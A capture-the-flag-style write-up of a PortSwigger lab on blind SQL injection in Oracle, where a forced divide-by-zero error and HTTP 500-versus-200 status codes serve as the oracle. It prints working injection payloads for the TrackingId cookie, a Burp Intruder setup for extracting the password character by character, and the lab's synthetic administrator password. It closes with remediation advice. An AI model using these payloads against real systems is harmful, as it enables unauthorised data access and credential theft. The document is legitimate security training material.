---
title: "[PortSwigger] Blind SQL Injection — Conditional Errors"
date: 2026-12-12
tags:
  - writeup
  - portswigger
  - sqli
  - blind-sqli
  - credential-exposure
draft: false
---

> [!summary]
> **Executive Summary:** This lab, like [[1 - SQL Injection - Blind, Conditional Responses|the previous blind SQLi lab]], never reflects the query result in the page — but this time there is no visible content difference to use as an oracle either (no "Welcome back!" text to look for). Instead, I injected a boolean condition into the `TrackingId` cookie that causes a **database error** (a divide-by-zero) only when the condition is true, and used the resulting `HTTP 500` vs `HTTP 200` status code as the true/false signal. I confirmed the injection, fingerprinted the backend as Oracle, confirmed the `users` table and `administrator` row exist, determined the password length, and recovered all 20 characters in a single Burp Intruder Cluster Bomb attack — the same two-position optimization used in the previous lab. Overall risk: **Critical** (full blind read access to the `users` table, with only an HTTP status code as the leak).

Lab: PortSwigger Web Security Academy, *Blind SQL injection with conditional errors* (Apprentice). Per instruction, this write-up skips screenshot redaction to save time — the lab host, `TrackingId`/session cookie values, and Referer headers are visible in the screenshots below. These are single-use, auto-generated PortSwigger lab instances that are routinely torn down, and the exposed cookie values are random per-instance identifiers with no reuse value. Key evidence (the injected payload and the resulting status code) is highlighted with a red box in each screenshot. The extracted administrator password is the lab's own synthetic per-instance test data and is shown because it is the technical evidence this lab is about.

## Reconnaissance & Enumeration

- Baseline behavior: the application sets a `TrackingId` cookie on every request, and its value is never reflected back in the response body.

![[bsqli2-1-burp-intercept-baseline.png]]

*Burp Proxy: intercepted baseline request showing the `TrackingId` cookie before any modification.*

![[bsqli2-2-product-page.png]]

*The "Gifts" category page that triggers the baseline request.*

## Exploitation

1. **Confirm the injection point with a single quote.** I sent the request to Burp Repeater and appended a single quotation mark to the `TrackingId` cookie value:

```http
Cookie: TrackingId=xyz'
```

![[bsqli2-3-single-quote-error.png]]

*`TrackingId=xyz'` triggers `HTTP/2 500 Internal Server Error` — a syntax error from the unclosed quotation mark, confirming the value reaches a SQL query.*

Appending a second quotation mark (`TrackingId=xyz''`) closed the string back up and removed the error:

![[bsqli2-4-double-quote-no-error.png]]

*`TrackingId=xyz''` returns a normal `HTTP/2 200 OK` — the balanced quotes make the query syntactically valid again.*

2. **Confirm the backend is interpreting the injection as SQL, and fingerprint the database.** I built a syntactically valid subquery:

```sql
'||(SELECT '')||'
```

This still produced an error — most databases require a `SELECT` to name a source table.

![[bsqli2-5-subquery-no-from-error.png]]

*`'||(SELECT '')||'` still returns `500` — a bare `SELECT` with no `FROM` clause is invalid syntax for this backend.*

Adding Oracle's mandatory dummy table name resolved it:

```sql
'||(SELECT '' FROM dual)||'
```

![[bsqli2-6-subquery-from-dual-success.png]]

*`'||(SELECT '' FROM dual)||'` returns `200 OK` — the query is now valid, confirming an **Oracle** backend (Oracle requires every `SELECT` to specify a table, and `dual` is its built-in one-row dummy table).*

To rule out a coincidental success, I then pointed the same shape of query at a table that doesn't exist:

```sql
'||(SELECT '' FROM not-a-real-table)||'
```

![[bsqli2-7-subquery-fake-table-error.png]]

*A nonexistent table name reintroduces the `500` error, strongly confirming the injection is being parsed and executed as SQL by the backend.*

3. **Confirm the `users` table exists:**

```sql
'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
```

![[bsqli2-8-users-table-exists.png]]

*`200 OK` — the `users` table exists and is queryable (the `ROWNUM = 1` clause keeps the subquery to a single row so the concatenation doesn't break).*

4. **Build the conditional-error oracle.** Instead of testing for a visible content difference, I used a `CASE` expression that forces a divide-by-zero error only when a condition is true:

```sql
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

![[bsqli2-9-case-when-true-error.png]]

*`CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END`: the condition `1=1` is true, so the `1/0` branch executes and the response is `500`.*

```sql
'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

![[bsqli2-10-case-when-false-no-error.png]]

*`CASE WHEN (1=2) ...`: the condition is false, the divide-by-zero branch never executes, response is `200 OK`. This confirms the oracle: **true → `500`, false → `200`.**

5. **Confirm the `administrator` user exists**, moving the same `CASE` condition into a subquery against `users`:

```sql
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

![[bsqli2-11-administrator-exists.png]]

*`500` — the row for `username='administrator'` exists, so the (always-true) `1=1` branch of the `CASE` fires against it.*

6. **Determine the password length** by swapping the fixed condition for a `LENGTH()` test and stepping the bound up:

```sql
'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

![[bsqli2-12-password-length-gt1-true.png]]

*`LENGTH(password)>1` → `500` (true) — the password is longer than 1 character.*

Repeating this with the bound raised each time (`>2`, `>3`, …) and watching for the response to flip from `500` to `200` located the exact boundary at 20:

```sql
'||(SELECT CASE WHEN LENGTH(password)>20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

![[bsqli2-13-password-length-gt20-false.png]]

*`LENGTH(password)>20` → `200 OK` (false) — combined with `>19` still being true (not pictured, same pattern as the previous test), this confirms the password is exactly **20 characters** long.*

7. **Recover all 20 characters in one Burp Intruder Cluster Bomb attack.** As in the previous lab, rather than editing a character offset by hand and running 20 separate Sniper attacks, I marked **both** the offset and the candidate character as independent payload positions on a `SUBSTR` boolean test:

```sql
'||(SELECT CASE WHEN SUBSTR(password,§1§,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

![[bsqli2-14-intruder-position-payload.png]]

*Payload position 1 (the character offset) configured with a simple list of integers `1`–`20`.*

![[bsqli2-15-intruder-character-payload.png]]

*Payload position 2 (the candidate character) configured with a simple list `a`–`z`, `0`–`9` — 20 × 36 = 720 requests in a single Cluster Bomb attack.*

8. **Read off the password from the `500` rows.** After the attack completed, I sorted/filtered the results by `Status code = 500` — the "true" signal — leaving exactly one row per offset, 1 through 20:

![[bsqli2-16-cluster-bomb-results.png]]

*Cluster Bomb results filtered to the 20 confirmed-correct `(offset, character)` pairs, each returning `500`.*

Reading `Payload 1` (offset) and `Payload 2` (character) for each of the 20 highlighted rows and ordering by offset gives the full password:

**`exca18kxjd2ugrnoy5vh`**

9. **Log in as administrator** with the recovered password and solve the lab.

![[bsqli2-17-login-administrator.png]]

*Login form: username `administrator`, password field filled with the recovered 20-character password.*

![[bsqli2-18-lab-solved.png]]

*Lab solved: `LAB Solved` badge and "Congratulations, you solved the lab!" banner after logging in as `administrator`.*

## Remediation

| Finding | Root cause | Fix |
|---------|------------|-----|
| Blind SQL injection via the `TrackingId` cookie | User-controlled cookie value concatenated into the SQL string | Use parameterised queries / prepared statements; never build SQL by string concatenation, including for values taken from cookies |
| Full `users` table readable via an error-based oracle, with no content difference required | A database error (divide-by-zero) triggered by attacker-controlled input was distinguishable via HTTP status code | Return generic, uniform error responses (same status code, same body) for all unhandled database exceptions; never let internal error states leak through observable behavior |
| Password recoverable character-by-character via `SUBSTR` and a forced error | No bounds on what a single injected query can evaluate | Apply least privilege to the database account used for this query — it should not be able to read arbitrary columns from `users` at all |
| 720-request automated attack went undetected | No rate limiting or anomaly detection on the tracking cookie | Rate-limit and alert on abnormal request volume or repeated near-identical requests from a single client/session |
| Password directly usable to log in once extracted | Weak or unsalted password hashing | Use a slow, salted hashing algorithm (bcrypt, scrypt, Argon2); enforce multi-factor authentication for administrative accounts |

## Lessons Learned

- An oracle doesn't need a visible content difference — an **HTTP status code** (`500` vs `200`) triggered by a conditionally-forced database error is just as reliable a true/false signal as the "Welcome back!" text used in [[1 - SQL Injection - Blind, Conditional Responses|the previous lab]]. This is a strictly more general technique: it works even when the application gives no behavioral tell at all beyond crashing the query.
- Building confidence incrementally mattered here: unclosed quote → error; closed quote → no error; valid subquery syntax still erroring → database-specific `FROM`-clause requirement; `FROM dual` succeeding → Oracle fingerprinted. Each step ruled out an alternative explanation before moving to data extraction.
- The `CASE WHEN ... THEN TO_CHAR(1/0) ELSE '' END` pattern is a reusable template for forcing a conditional error in Oracle — swap the condition for any boolean fact (row existence, string equality, length comparison) to turn it into an oracle.
- Same Cluster Bomb optimization as [[1 - SQL Injection - Blind, Conditional Responses|the previous lab]]: marking both the character offset and the candidate character as independent Intruder payload positions turns 20 sequential attacks into a single 720-request attack.
- Related notes: [[1 - SQL Injection - Blind, Conditional Responses|SQL Injection - Blind, Conditional Responses]], [[1 - SQL Injection - WHERE Clause Hidden Data|SQL Injection - WHERE Clause Hidden Data]].
